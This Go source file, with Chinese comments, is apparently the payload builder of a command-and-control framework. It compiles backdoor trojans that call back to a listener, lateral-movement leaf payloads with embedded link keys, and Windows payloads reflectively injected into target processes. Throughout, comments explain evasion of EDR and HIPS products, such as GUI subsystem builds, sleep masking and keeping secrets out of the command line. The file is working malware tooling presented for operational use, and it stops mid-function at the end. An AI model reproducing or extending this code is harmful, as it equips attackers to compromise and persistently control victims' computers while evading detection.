package main

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"xuantong/sdk/beaconsdk"
	pb "xuantong/sdk/proto"
	"xuantong/sdk/routes"
	"xuantong/sdk/workersdk"
)

// 载荷生成（builder-menu/v1）与横向叶子载荷编译。
//
// 横向链路的叶子载荷必须由**本节点**编译（规范 §10.1：lateral_v1 蕴含
// builder_v1）：载荷里内嵌 per-link link_key，master 不经手、也不跨节点拼装。
//
// 编译需要 Go 工具链与 beacon 源码树；两者缺任一项时载荷生成整体不可用，
// 但节点照常启动（菜单返回 available=false + 可读原因），其余能力不受影响。
//
// 编译产物经 push_grants 推到文件节点数据面：监听器**不持有**文件节点的接入
// 密钥，只能用 master 申请的一次性凭据走数据面，不能调控制面的对象读写。

// 载荷生成器支持的菜单键。
const (
	// payloadTrojan 是常规 XTLP/1 后门可执行文件。
	payloadTrojan = "trojan"
	// payloadLateralLeaf 是横向链路叶子载荷（内嵌 link_id / link_key）。
	payloadLateralLeaf = "lateral_leaf"
	// payloadWindowsShellcode 是 Windows 注入载荷（windows/amd64 或 windows/386
	// PE 映像的 hex 文本）：master 的进程注入（0xB4）与进程克隆（0xA3）编排按
	// 这个菜单键调用 GeneratePayload，并按目标进程架构请求 amd64 或 386；产物
	// 同时写后门产物分区与常驻/中转分区；后门侧按 PE 反射加载执行（Windows 7 可用）。
	payloadWindowsShellcode = "windows_shellcode"
)

// 编译选项。
const (
	// compileTrimpath 是去掉绝对路径的编译选项（默认选中）。
	compileTrimpath = "trimpath"
	// compileWin7 是按 Windows 7 兼容目标编译（用 go 1.20 工具链）。
	compileWin7 = "win7"
	// compileConsole 显式保留控制台窗口（仅调试用）。
	//
	// Windows 目标默认用 `-H=windowsgui` 把 PE 子系统设成 GUI：双击/被投递执行
	// 时不会创建控制台窗口（黑色窗口），从源头避免运行期调用
	// ShowWindow/FreeConsole 这类容易被 HIPS 盯上的“隐藏窗口”手法。
	compileConsole = "console"
)

// artifact 是一次编译产物。
type artifact struct {
	// objectKey 是文件节点 trojan 桶里的对象 key。
	objectKey string
	// filename 是产物文件名。
	filename string
	// sha256 是产物的 sha256（hex）。
	sha256 string
	// sizeBytes 是产物的字节数。
	sizeBytes int64
}

// payloadBuilder 编译并推送后门载荷。
type payloadBuilder struct {
	// cfg 是编译器的配置（工具链、源码树、工作目录）。
	cfg builderConfig
	// psk 是数据面 PSK：叶子载荷要带上它（控制面跑在链路上，仍要认证）。
	psk string
	// listenerAddr 是后门回连的监听器数据面地址（host:port）。
	//
	// 常规后门（trojan）必须带它：载荷里的配置优先于配置文件，缺了这个地址
	// 后门启动即退出。
	listenerAddr string
}

// newPayloadBuilder 构造编译器。
func newPayloadBuilder(cfg builderConfig, psk, listenerAddr string) *payloadBuilder {
	return &payloadBuilder{cfg: cfg, psk: psk, listenerAddr: listenerAddr}
}

// disableSleepMask 报告生成载荷是否应写入 disable_sleep_mask=true。
//
// 1.9.2 起默认开启（builderConfig.DisableSleepMask=false）：采用 in-thread
// 睡眠掩码 + 默认 needles 堆范围，兼顾隐蔽与在线稳定；需要排障/兼容时可在
// tcp.json 的 lateral.builder 中显式设置 disable_sleep_mask=true 关闭。
func (b *payloadBuilder) disableSleepMask() bool {
	return b.cfg.DisableSleepMask
}

// available 判断编译能力是否齐备（工具链 + 源码树）。
func (b *payloadBuilder) available() (bool, string) {
	if strings.TrimSpace(b.cfg.BeaconSrc) == "" {
		return false, "未配置 beacon 源码树（tcp.json 的 lateral.builder.beacon_src）"
	}
	if info, err := os.Stat(b.cfg.BeaconSrc); err != nil || !info.IsDir() {
		return false, "beacon 源码树不存在：" + b.cfg.BeaconSrc
	}
	if _, _, err := b.toolchain(runtime.GOOS, false); err != nil {
		return false, err.Error()
	}
	return true, ""
}

// buildStagerPayload 编译 CS 风格下载服务要投放的常规后门载荷（windows/amd64）。
//
// 载荷内嵌数据面回连地址与 PSK，走的是与 GeneratePayload 的 trojan 完全相同的
// 编译/注入路径。产物读进内存后删除临时目录：下载服务只从内存提供字节，不落盘。
//
// 目标机优先按 Windows 7 兼容编译（配置了 target_go_bin 时用 go 1.20 工具链）：
// 下载服务的投放目标经常是 Win7，用 1.21+ 工具链编出来的产物在目标上启动即挂。
func (b *payloadBuilder) buildStagerPayload(ctx context.Context) (*stagedPayload, error) {
	if ok, reason := b.available(); !ok {
		return nil, errors.New(reason)
	}
	if strings.TrimSpace(b.listenerAddr) == "" {
		return nil, errors.New("节点未配置后门回连地址（listener_sdk.json 的 public_addr），无法编译 payload")
	}
	compileOptions := []string{compileTrimpath}
	if strings.TrimSpace(b.cfg.TargetGoBin) != "" {
		compileOptions = append(compileOptions, compileWin7)
	}
	leaf, err := buildLeafConfig(leafConfig{
		PSK:              b.psk,
		ListenerAddr:     b.listenerAddr,
		DisableSleepMask: b.disableSleepMask(),
	}, "", false)
	if err != nil {
		return nil, err
	}
	built, err := b.compile(ctx, "windows", "amd64", compileOptions, leaf)
	if err != nil {
		return nil, err
	}
	defer os.RemoveAll(built.dir)
	data, err := os.ReadFile(built.path)
	if err != nil {
		return nil, fmt.Errorf("读取编译产物失败：%w", err)
	}
	if len(data) == 0 {
		return nil, errors.New("编译产物为空")
	}
	return &stagedPayload{
		filename:  built.filename,
		data:      data,
		sha256:    built.sha256,
		sizeBytes: built.sizeBytes,
	}, nil
}

// toolchain 返回目标平台用的 Go 工具链（可执行文件 + GOROOT）。
//
// Windows 7 目标必须用 target_go_bin：Go 1.21 起不再支持 Windows 7，用 1.27
// 的工具链编出来的二进制在 Win7 上启动即挂（无任何输出）。
func (b *payloadBuilder) toolchain(targetOS string, win7 bool) (string, string, error) {
	goBin := strings.TrimSpace(b.cfg.GoBin)
	target := strings.TrimSpace(b.cfg.TargetGoBin)
	switch {
	case win7:
		if target == "" {
			return "", "", errors.New("Windows 7 目标需要 go 1.20 工具链（tcp.json 的 lateral.builder.target_go_bin）")
		}
		goBin = target
	case targetOS == "windows" && target != "":
		goBin = target
	}
	if goBin == "" {
		goBin = "go"
	}
	resolved, err := exec.LookPath(goBin)
	if err != nil {
		return "", "", fmt.Errorf("找不到 Go 工具链 %q：%w", goBin, err)
	}
	return resolved, gorootOf(resolved), nil
}

// gorootOf 由工具链可执行文件位置推导 GOROOT（<root>/bin/go → <root>）。
//
// 必须先解析符号链接再推导：发行包与包管理器通常把 go 装成
// `/usr/local/bin/go → /usr/local/go/bin/go` 这样的软链。按软链路径推导会得到
// `/usr/local`，GOROOT 随之指错——编译时**所有标准库**都会报
// "package xxx is not in GOROOT"，而根因只是一层软链。实机部署时踩到过。
func gorootOf(goBin string) string {
	real := goBin
	if evaluated, err := filepath.EvalSymlinks(goBin); err == nil {
		real = evaluated
	}
	return filepath.Dir(filepath.Dir(real))
}

// GetBuilderMenu 返回标准五段式生成参数菜单。
//
// 工具链缺失时**不整体失败**：返回 available=false + 全禁用选项与原因，让
// master 能展示「缺什么」，而不是报「节点未升级」。
func (s *service) GetBuilderMenu(ctx context.Context, req *pb.BuilderMenuReq) (*pb.BuilderMenuRsp, error) {
	targetOS := strings.TrimSpace(req.GetOs())
	targetArch := strings.TrimSpace(req.GetArch())
	if targetOS == "" {
		targetOS = "windows"
	}
	if targetArch == "" {
		targetArch = "amd64"
	}
	menu, err := s.builder.menu(targetOS, targetArch)
	if err != nil {
		return &pb.BuilderMenuRsp{Ok: false, Message: err.Error()}, nil
	}
	if verr := workersdk.ValidateBuilderMenu(menu); verr != nil {
		return &pb.BuilderMenuRsp{Ok: false, Message: "生成参数菜单不合规：" + verr.Error()}, nil
	}
	return &pb.BuilderMenuRsp{Ok: true, Menu: menu}, nil
}

// shellcodeArchSupported 判断目标平台是否支持注入/克隆载荷（windows_shellcode）。
//
// 0xB4/0xA3 面向 Windows 进程：x64 目标（amd64，PE32+）与 x86 目标（386，PE32）
// 都可生成；arm64 与 Linux 等其它目标保持禁用（菜单置灰 + 可读原因，不产出载荷）。
func shellcodeArchSupported(targetOS, targetArch string) bool {
	if targetOS != "windows" {
		return false
	}
	return targetArch == "amd64" || targetArch == "386"
}

// menu 组装五段式菜单。
func (b *payloadBuilder) menu(targetOS, targetArch string) (*pb.BuilderMenu, error) {
	available, reason := b.available()
	// 注入/克隆载荷在 Windows x64/x86 目标上可用（0xB4/0xA3 面向 Windows 进程；
	// Linux 与 arm64 明确回报不支持）。菜单按请求的目标平台动态置灰，让 master
	// 侧看到的是「当前不可用 + 原因」，而不是点下去必然失败。
	shellcodeOption := &pb.BuilderOption{
		Value: payloadWindowsShellcode,
		Label: "Windows 注入载荷（注入/克隆）",
		Help: "windows/amd64 或 windows/386 可执行映像（hex 文本），供 master 的进程注入（0xB4）与进程克隆（0xA3）编排按目标进程架构选用；" +
			"后门侧按 PE 反射加载注入目标进程（Windows 7 可用）。同一次生成会同时推送到后门产物分区与常驻/中转分区。",
		Enabled: shellcodeArchSupported(targetOS, targetArch),
	}
	if !shellcodeOption.Enabled {
		shellcodeOption.DisabledReason = "仅支持 windows/amd64 与 windows/386 目标（进程注入与克隆面向 Windows x64/x86 进程；arm64 与其它系统暂不支持）"
	}
	// 默认 GUI 子系统已经隐藏控制台窗口；console 选项只给调试用（会露出黑窗，
	// 且更容易被 360/EDR 的行为检测命中，不建议在目标机上使用）。
	consoleOption := &pb.BuilderOption{
		Value: compileConsole,
		Label: "保留控制台窗口（调试）",
		Help: "默认把 PE 子系统设为 GUI（Windows 目标不创建控制台窗口，避免黑窗，也不调用运行期隐藏 API）；" +
			"勾选后保留控制台窗口，仅用于调试，不建议在目标上使用。",
		Enabled: targetOS == "windows",
	}
	if !consoleOption.Enabled {
		consoleOption.DisabledReason = "仅 Windows 目标有控制台窗口问题"
	}
	menu := &pb.BuilderMenu{
		MenuVersion: workersdk.BuilderMenuVersion,
		Os:          targetOS,
		Arch:        targetArch,
		Available:   available,
		TargetOs: &pb.BuilderSection{
			Help:    "选择目标操作系统。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: "windows", Label: "Windows", Help: "Windows 目标（Windows 7 需要 go 1.20 工具链）。", Enabled: true, DefaultSelected: targetOS == "windows"},
				{Value: "linux", Label: "Linux", Help: "Linux 目标。", Enabled: true, DefaultSelected: targetOS == "linux"},
			},
		},
		TargetArch: &pb.BuilderSection{
			Help:    "选择目标架构。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: "amd64", Label: "amd64", Help: "64 位 x86。", Enabled: true, DefaultSelected: targetArch == "amd64"},
				{Value: "386", Label: "386", Help: "32 位 x86。", Enabled: true, DefaultSelected: targetArch == "386"},
				{Value: "arm64", Label: "arm64", Help: "64 位 ARM。", Enabled: true, DefaultSelected: targetArch == "arm64"},
			},
		},
		CompileOptions: &pb.BuilderSection{
			Help:    "编译选项。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: compileTrimpath, Label: "去除构建路径", Help: "用 -trimpath 去掉源码绝对路径。", Enabled: true, DefaultSelected: true},
				{Value: compileWin7, Label: "Windows 7 兼容", Help: "用 go 1.20 工具链编译，产物可在 Windows 7 上运行。", Enabled: true, DefaultSelected: false},
				consoleOption,
			},
		},
		PayloadGeneration: &pb.BuilderSection{
			Help:    "选择要生成的载荷。",
			Enabled: true,
			Options: []*pb.BuilderOption{
				{Value: payloadTrojan, Label: "XTLP/1 后门", Help: "常规后门可执行文件，直连监听器数据面。", Enabled: true, DefaultSelected: true},
				{Value: payloadLateralLeaf, Label: "横向链路叶子", Help: "横向链路叶子载荷：内嵌 link_id 与 per-link link_key，控制面经链路接入。", Enabled: true, DefaultSelected: false},
				shellcodeOption,
			},
		},
		SpecialParams: &pb.BuilderSection{
			Help:           "本节点不使用特殊参数。",
			Enabled:        false,
			DisabledReason: "本节点不提供特殊参数：编译参数全部由上面四段决定。",
			Options:        []*pb.BuilderOption{},
		},
	}
	if !available {
		// 工具链不可用：全段置灰并说明缺什么，master 能照原样展示。
		disableAll(menu, reason)
	}
	return menu, nil
}

// disableAll 把菜单所有段与选项置灰。
func disableAll(menu *pb.BuilderMenu, reason string) {
	sections := []*pb.BuilderSection{
		menu.TargetOs, menu.TargetArch, menu.CompileOptions, menu.PayloadGeneration, menu.SpecialParams,
	}
	for _, s := range sections {
		if s == nil {
			continue
		}
		s.Enabled = false
		s.DisabledReason = reason
		for _, opt := range s.Options {
			opt.Enabled = false
			opt.DisabledReason = reason
			opt.DefaultSelected = false
		}
	}
	menu.Available = false
}

// GeneratePayload 按菜单键生成载荷并推到文件节点。
func (s *service) GeneratePayload(ctx context.Context, req *pb.GeneratePayloadReq) (*pb.GeneratePayloadRsp, error) {
	rsp := &pb.GeneratePayloadRsp{}
	targetOS := strings.TrimSpace(req.GetOs())
	targetArch := strings.TrimSpace(req.GetArch())
	menu, err := s.builder.menu(targetOS, targetArch)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	if !menu.GetAvailable() {
		rsp.Message = "本节点当前不具备载荷编译能力"
		return rsp, nil
	}
	// 二次校验：payload / os / arch / compile_options 必须都在菜单里且可用。
	payload := strings.TrimSpace(req.GetPayload())
	if !menuHasOption(menu.PayloadGeneration, payload) {
		rsp.Message = "未知的载荷类型：" + payload
		return rsp, nil
	}
	if !menuHasOption(menu.TargetOs, targetOS) || !menuHasOption(menu.TargetArch, targetArch) {
		rsp.Message = "目标系统/架构不在菜单内"
		return rsp, nil
	}
	for _, opt := range req.GetCompileOptions() {
		if !menuHasOption(menu.CompileOptions, strings.TrimSpace(opt)) {
			rsp.Message = "未知的编译选项：" + opt
			return rsp, nil
		}
	}
	if len(req.GetPushGrants().GetTrojanCredential()) == 0 || strings.TrimSpace(req.GetPushGrants().GetBeaconAddr()) == "" {
		// 没有推送凭据就**不能**把产物留在本地：master 是唯一的取件方。
		rsp.Message = "缺少产物推送凭据（push_grants）"
		return rsp, nil
	}

	switch payload {
	case payloadLateralLeaf:
		// 手工生成叶子载荷：链路参数由操作员在特殊参数里给——本节点不支持，
		// 叶子必须经 CreateLateralLink 生成（那里才有 per-link 密钥）。
		rsp.Message = "横向叶子载荷必须经创建链路生成（内嵌 per-link link_key），不支持直接生成"
		return rsp, nil
	case payloadWindowsShellcode:
		// 注入/克隆载荷：按目标架构（amd64/386）编译 windows 后门 → 把整份 PE
		// 映像转成 hex 文本 → 同时写入后门产物分区与常驻/中转分区（详见
		// generateWindowsShellcode）。
		return s.generateWindowsShellcode(ctx, req, rsp)
	case payloadTrojan:
	default:
		rsp.Message = "未知的载荷类型：" + payload
		return rsp, nil
	}

	// 常规后门也注入完整配置：0xA8 插件取件与 0xA5/0xA6 文件面依赖 file_node
	// 路由，缺了它们生成物虽然能上线，但插件/文件功能全部不可用；缺路由时
	// 直接拒绝，避免再产出“功能残缺”的载荷。
	leaf, err := buildLeafConfig(leafConfig{
		PSK:              s.builder.psk,
		ListenerAddr:     s.builder.listenerAddr,
		DisableSleepMask: s.builder.disableSleepMask(),
	}, req.GetFileMetaJson(), true)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	built, err := s.builder.compile(ctx, targetOS, targetArch, req.GetCompileOptions(), leaf)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	defer os.RemoveAll(built.dir)

	objectKey, err := s.builder.pushArtifact(ctx, req.GetPushGrants(), req.GetFileMetaJson(), built, req.GetOperator())
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	rsp.Ok = true
	rsp.Payload = payload
	rsp.Filename = built.filename
	rsp.ObjectKey = objectKey
	rsp.SizeBytes = built.sizeBytes
	rsp.Size = fmt.Sprintf("%d 字节", built.sizeBytes)
	rsp.Sha256 = built.sha256
	return rsp, nil
}

// generateWindowsShellcode 生成注入/克隆用的 windows/amd64 或 windows/386 载荷并推到文件节点。
//
// 目标架构由 req.arch 决定：amd64 → PE32+（x64 进程），386 → PE32（x86 进程，
// 含 64 位系统上 WOW64 运行的 32 位目标）；实际编译与元数据架构段都跟随
// targetArch（不能硬编码 amd64）。
//
// 与平台内置监听器的产物语义一致（internal/httpworker/rpcserver/payload.go）：
//   - 产物先写后门产物分区（trojan 凭据）：登记元数据，操作员据此溯源
//     「哪台机器跑的是哪份产物」；ObjectKey 回填这一份；
//   - 同一份字节再写常驻/中转分区（shellcode 凭据）：注入编排由 master 铸发
//     绑定中转分区独立对象 key 的凭据，生成器流程绑定 shellcode 常驻 key；
//     ShellcodeObjectKey 回填本次实际落地的 key。
//
// 字节内容是 **PE 映像的 hex 文本**：sha256 与 size 都按 hex 文本计算/上报
// （master 的产物台账与 StatObject 尺寸校验都用这两个值），后门取件后先校验
// 摘要再解码，按反射加载注入目标进程。
func (s *service) generateWindowsShellcode(ctx context.Context, req *pb.GeneratePayloadReq, rsp *pb.GeneratePayloadRsp) (*pb.GeneratePayloadRsp, error) {
	targetOS := strings.TrimSpace(req.GetOs())
	targetArch := strings.TrimSpace(req.GetArch())
	if !shellcodeArchSupported(targetOS, targetArch) {
		rsp.Message = "进程注入/克隆载荷仅支持 windows/amd64 与 windows/386 目标"
		return rsp, nil
	}
	if strings.TrimSpace(s.builder.listenerAddr) == "" {
		// 载荷里的配置优先于旁置配置文件：没有回连地址，注入出来的实例连不上。
		rsp.Message = "节点未配置后门回连地址（public_addr），无法生成注入载荷"
		return rsp, nil
	}
	grants := req.GetPushGrants()
	if strings.TrimSpace(grants.GetShellcodeCredential()) == "" {
		// 注入依赖常驻/中转分区里的那一份对象；没有凭据就不产生产物，避免
		// 返回一个 master 拿不到载荷的「成功」。
		rsp.Message = "缺少常驻载荷推送凭据（push_grants.shellcode_credential）"
		return rsp, nil
	}
	beaconID, err := newInjectedBeaconID()
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	leaf, err := buildLeafConfig(leafConfig{
		PSK:              s.builder.psk,
		ListenerAddr:     s.builder.listenerAddr,
		BeaconID:         beaconID,
		DisableSleepMask: s.builder.disableSleepMask(),
	}, req.GetFileMetaJson(), true)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	built, err := s.builder.compile(ctx, targetOS, targetArch, req.GetCompileOptions(), leaf)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	defer os.RemoveAll(built.dir)

	sc, err := buildWindowsShellcode(built.path)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	// 元数据第三段是载荷标识：平台口径为 operator|arch|payload_salt，这里用
	// 本次构建独立的 beacon_id 充当身份标识（它决定注入实例在台账里的主机身份）。
	// 架构段必须是实际目标架构（386 载荷不能标成 amd64）。
	extra := shellcodeMetaExtra(req.GetOperator(), targetArch, beaconID)
	trojanKey, err := s.builder.pushArtifactData(ctx, grants, req.GetFileMetaJson(),
		grants.GetTrojanCredential(), sc.filename, sc.data, extra)
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	shellcodeKey, err := s.builder.pushArtifactData(ctx, grants, req.GetFileMetaJson(),
		grants.GetShellcodeCredential(), sc.filename, sc.data, "")
	if err != nil {
		rsp.Message = err.Error()
		return rsp, nil
	}
	rsp.Ok = true
	rsp.Payload = payloadWindowsShellcode
	rsp.Filename = sc.filename
	rsp.ObjectKey = trojanKey
	rsp.ShellcodeObjectKey = shellcodeKey
	rsp.SizeBytes = sc.sizeBytes
	rsp.Size = fmt.Sprintf("%d 字节", sc.sizeBytes)
	rsp.Sha256 = sc.sha256
	rsp.ArtifactRole = payloadWindowsShellcode
	return rsp, nil
}

// shellcodeMetaExtra 组装注入载荷推送元数据（平台口径：operator|arch|payload_salt）。
//
// 第二段是实际目标架构（amd64 / 386）：文件节点按它登记产物架构，master 也据此
// 对账；写成硬编码 amd64 会让 386 载荷的元数据与产物不符。
func shellcodeMetaExtra(operator, targetArch, beaconID string) string {
	return strings.TrimSpace(operator) + "|" + targetArch + "|" + beaconID
}

// menuHasOption 判断段里是否有该 value 的**可用**选项。
func menuHasOption(section *pb.BuilderSection, value string) bool {
	if section == nil || !section.GetEnabled() {
		return false
	}
	for _, opt := range section.GetOptions() {
		if opt.GetValue() == value && opt.GetEnabled() {
			return true
		}
	}
	return false
}

// buildLDFlags 返回 go build 的 -ldflags 值。
//
// Windows 目标默认追加 `-H=windowsgui`：把 PE 子系统设为 GUI，进程启动时系统
// 不分配控制台，也就没有黑色控制台窗口。控制台调试构建可显式传 compileConsole
// 保留窗口。
func buildLDFlags(targetOS string, compileOptions []string) string {
	flags := "-s -w"
	if targetOS == "windows" && !hasCompileOption(compileOptions, compileConsole) {
		flags += " -H=windowsgui"
	}
	return flags
}

// hasCompileOption 判断编译选项列表里是否包含指定项（忽略首尾空白）。
func hasCompileOption(options []string, want string) bool {
	for _, opt := range options {
		if strings.TrimSpace(opt) == want {
			return true
		}
	}
	return false
}

// leafConfig 是编译进生成载荷的配置（beacon.json 的等价物）。
//
// 字段名与形状必须与后门模块的 config 结构逐字一致：载荷里带的是 base64 的
// JSON，后门启动时按同一套键名解析。
//
// 为什么必须完整：嵌入配置**完全替代**旁置 beacon.json（见 beacon-tcp/config.go
// 的 loadConfig）。早期这里只注入回连地址/PSK/链路参数，生成物虽然能上线，
// 但 0xA8 插件取件与 0xA5/0xA6 文件面会因为缺 file_node 路由直接报“未配置
// 插件拉取路由”；jitter 也会退化成 0（固定 5 秒轮询）。因此这里补全与手工
// beacon.json 等价的字段，并由 buildLeafConfig 统一补默认值、注入文件节点路由。
type leafConfig struct {
	// ListenerAddr 是后门回连的监听器数据面地址（host:port）。
	//
	// 横向叶子走链路、不直连，这个字段对它没有意义；但常规后门（trojan）
	// 必须有它——载荷里的配置**优先于**配置文件，没有它后门启动即退出。
	ListenerAddr string `json:"listener_addr,omitempty"`
	// PSK 是数据面预共享密钥（控制面跑在链路上仍要认证）。
	PSK string `json:"psk"`
	// BeaconID 是可选的手工指定主机标识。
	//
	// 注入/克隆生成的 shellcode 载荷必须带一个**本次构建独立**的随机标识：
	// 它与在跑的后门用同一个 beacon_id 时，监听器台账里是同一台主机，注入
	// 出来的实例既不会新增主机记录、也拿不到自己的任务队列（平台内置实现用
	// 构建级 BeaconSalt 达到同样效果）。
	BeaconID string `json:"beacon_id,omitempty"`
	// SleepSeconds 是心跳/轮询间隔（秒）。
	SleepSeconds int `json:"sleep_seconds,omitempty"`
	// JitterPercent 是心跳抖动百分比（0-90）。
	JitterPercent int `json:"jitter_percent,omitempty"`
	// DisableSleepMask 关闭睡眠混淆（Windows x64 默认开启）。
	DisableSleepMask bool `json:"disable_sleep_mask,omitempty"`
	// SleepMaskHeap 是睡眠混淆的堆加密模式：auto / full / needles / off。
	SleepMaskHeap string `json:"sleep_mask_heap,omitempty"`
	// StartupDelaySeconds 是首次回连前的随机延迟基数（秒）。
	StartupDelaySeconds int `json:"startup_delay_seconds,omitempty"`
	// Remark 是随上线信息上报的初始备注。
	Remark string `json:"remark,omitempty"`
	// FileNode 是 0xA8 插件取件 / 0xA5 文件投递 / 0xA6 文件回传所需的
	// 文件节点路由。任务内容只带地址与一次性凭据，路由属于后门部署配置。
	FileNode leafFileNodeConfig `json:"file_node,omitempty"`
	// Lateral 是横向链路参数。
	Lateral leafLateralConfig `json:"lateral"`
}

// leafFileNodeConfig 是生成载荷里内嵌的文件节点路由。
//
// 下标与 SDK routes 包一致：plugin_route=RAPI[1]（插件取件；0xA5 也共用这条
// WS 拉取路由），push_route=RAPI[2]（0xA6 回传）。0xA3/0xB4 的一次性 payload
// 拉取路由由任务第 2 段给出，不写入编译期配置。
type leafFileNodeConfig struct {
	// PluginRoute 是插件拉取路由（RAPI[1]）。
	PluginRoute string `json:"plugin_route,omitempty"`
	// PushRoute 是文件回传路由（RAPI[2]）。
	PushRoute string `json:"push_route,omitempty"`
}

// 生成载荷的配置默认值：与手工 `-init` 生成的 beacon.json 对齐。
//
// 这些值以前只存在于后门运行期缺省逻辑里：jitter 在 applyDefaults 中缺省为
// 0，导致生成载荷固定 5 秒轮询。统一在这里写入编译期配置，生成物与手工
// 配置行为一致。
const (
	builderDefaultSleepSeconds        = 5
	builderDefaultJitterPercent       = 20
	builderDefaultStartupDelaySeconds = 2
	builderDefaultSleepMaskHeap       = "auto"
)

// buildLeafConfig 组装要注入后门的完整配置：补运行默认值，并从文件节点
// meta_json 提取 file_node 路由。
//
// requireFileRoutes 为 true 时，缺路由（或 meta_json 非法）直接报错：0xA8 /
// 0xA5 / 0xA6 都依赖它，生成一个“能上线但插件/文件面不可用”的载荷比生成失败
// 更难排查（用户已实际踩到“未配置插件拉取路由”）。只有不接文件面的投放路径
// （stager）才允许无路由。
func buildLeafConfig(base leafConfig, fileMetaJSON string, requireFileRoutes bool) (*leafConfig, error) {
	cfg := base
	if cfg.SleepSeconds <= 0 {
		cfg.SleepSeconds = builderDefaultSleepSeconds
	}
	if cfg.JitterPercent <= 0 {
		cfg.JitterPercent = builderDefaultJitterPercent
	}
	if cfg.StartupDelaySeconds <= 0 {
		cfg.StartupDelaySeconds = builderDefaultStartupDelaySeconds
	}
	if strings.TrimSpace(cfg.SleepMaskHeap) == "" {
		cfg.SleepMaskHeap = builderDefaultSleepMaskHeap
	}
	raw := strings.TrimSpace(fileMetaJSON)
	if raw == "" {
		if requireFileRoutes && (strings.TrimSpace(cfg.FileNode.PluginRoute) == "" ||
			strings.TrimSpace(cfg.FileNode.PushRoute) == "") {
			return nil, errors.New("缺少文件节点路由（file_meta_json）：无法写入插件/文件面所需的 file_node 配置")
		}
		return &cfg, nil
	}
	fn, err := fileNodeConfigFromMeta(raw)
	if err != nil {
		return nil, err
	}
	cfg.FileNode = fn
	return &cfg, nil
}

// fileNodeConfigFromMeta 从文件节点 meta_json 的 routes 数组提取后门需要的
// 两条数据面路由。
//
// 路由数组下标是平台契约（SDK routes 包）：1=插件拉取、2=文件回传；不能拿
// 拉取路由顶替推送路由（文件节点按槽位挂不同 handler）。
func fileNodeConfigFromMeta(raw string) (leafFileNodeConfig, error) {
	var meta workersdk.FileMeta
	if err := json.Unmarshal([]byte(raw), &meta); err != nil {
		return leafFileNodeConfig{}, fmt.Errorf("文件节点 meta_json 非法：%w", err)
	}
	if len(meta.Routes) <= routes.IdxPush {
		return leafFileNodeConfig{}, fmt.Errorf(
			"文件节点数据面路由不足（%d 条，至少需要 %d 条）：无法写入 file_node 配置",
			len(meta.Routes), routes.IdxPush+1)
	}
	pluginRoute := strings.TrimSpace(meta.Routes[routes.IdxPluginPull])
	pushRoute := strings.TrimSpace(meta.Routes[routes.IdxPush])
	if pluginRoute == "" {
		return leafFileNodeConfig{}, errors.New("文件节点 meta_json 缺少插件拉取路由（routes[1]）")
	}
	if pushRoute == "" {
		return leafFileNodeConfig{}, errors.New("文件节点 meta_json 缺少文件回传路由（routes[2]）")
	}
	return leafFileNodeConfig{PluginRoute: pluginRoute, PushRoute: pushRoute}, nil
}

// leafLateralConfig 是叶子载荷里的横向链路段。
type leafLateralConfig struct {
	Role      string `json:"role"`
	LinkID    string `json:"link_id"`
	LinkKey   string `json:"link_key"`
	Transport string `json:"transport"`
	Direction string `json:"direction"`
	Address   string `json:"address"`
}

// buildLeaf 编译横向叶子载荷并推到文件节点。
//
// 叶子配置里内嵌 per-link link_key：它与节点侧派生出的那把是同一把，握手靠它
// 相互认证。link_key 只出现在载荷字节里与节点内存里，不进台账、不进日志。
func (b *payloadBuilder) buildLeaf(ctx context.Context, req *pb.CreateLateralLinkReq, linkID, linkKey, leafAddr string) (artifact, error) {
	targetOS := strings.TrimSpace(req.GetOs())
	targetArch := strings.TrimSpace(req.GetArch())
	if targetOS == "" {
		targetOS = "windows"
	}
	if targetArch == "" {
		targetArch = "amd64"
	}
	leaf, err := buildLeafConfig(leafConfig{
		PSK:              b.psk,
		DisableSleepMask: b.disableSleepMask(),
		Lateral: leafLateralConfig{
			Role:      "leaf",
			LinkID:    linkID,
			LinkKey:   linkKey,
			Transport: strings.TrimSpace(req.GetTransport()),
			Direction: strings.TrimSpace(req.GetDirection()),
			Address:   leafAddr,
		},
	}, req.GetFileMetaJson(), true)
	if err != nil {
		return artifact{}, err
	}
	built, err := b.compile(ctx, targetOS, targetArch, nil, leaf)
	if err != nil {
		return artifact{}, err
	}
	defer os.RemoveAll(built.dir)

	grants := req.GetPushGrants()
	if grants == nil || grants.GetTrojanCredential() == "" || strings.TrimSpace(grants.GetBeaconAddr()) == "" {
		return artifact{}, errors.New("缺少产物推送凭据（push_grants）")
	}
	objectKey, err := b.pushArtifact(ctx, grants, req.GetFileMetaJson(), built, req.GetOperator())
	if err != nil {
		return artifact{}, err
	}
	out := built.artifact
	out.objectKey = objectKey
	return out, nil
}

// builtPayload 是一次编译的结果。
type builtPayload struct {
	// dir 是产物所在目录（调用方负责清理）。
	dir string
	// path 是产物文件路径。
	path string
	// filename 是产物文件名。
	filename string
	// sha256 是产物摘要。
	sha256 string
	// sizeBytes 是产物字节数。
	sizeBytes int64
	// artifact 是产物元数据。
	artifact artifact
}

// compile 用 Go 工具链编译 beacon 源码树，把配置注进二进制。
//
// 配置经 `-overlay` 替换 beacon 源码树里的 config_default.go 注入（不走
// 命令行参数，避免 PSK / link_key 出现在 /proc/<pid>/cmdline 里）；叶子载荷
// 要自带 link_key，不能依赖旁置的配置文件。
func (b *payloadBuilder) compile(ctx context.Context, targetOS, targetArch string, compileOptions []string, leaf *leafConfig) (*builtPayload, error) {
	if ok, reason := b.available(); !ok {
		return nil, errors.New(reason)
	}
	win7 := false
	for _, opt := range compileOptions {
		if strings.TrimSpace(opt) == compileWin7 {
			win7 = true
		}
	}
	goBin, goroot, err := b.toolchain(targetOS, win7)
	if err != nil {
		return nil, err
	}
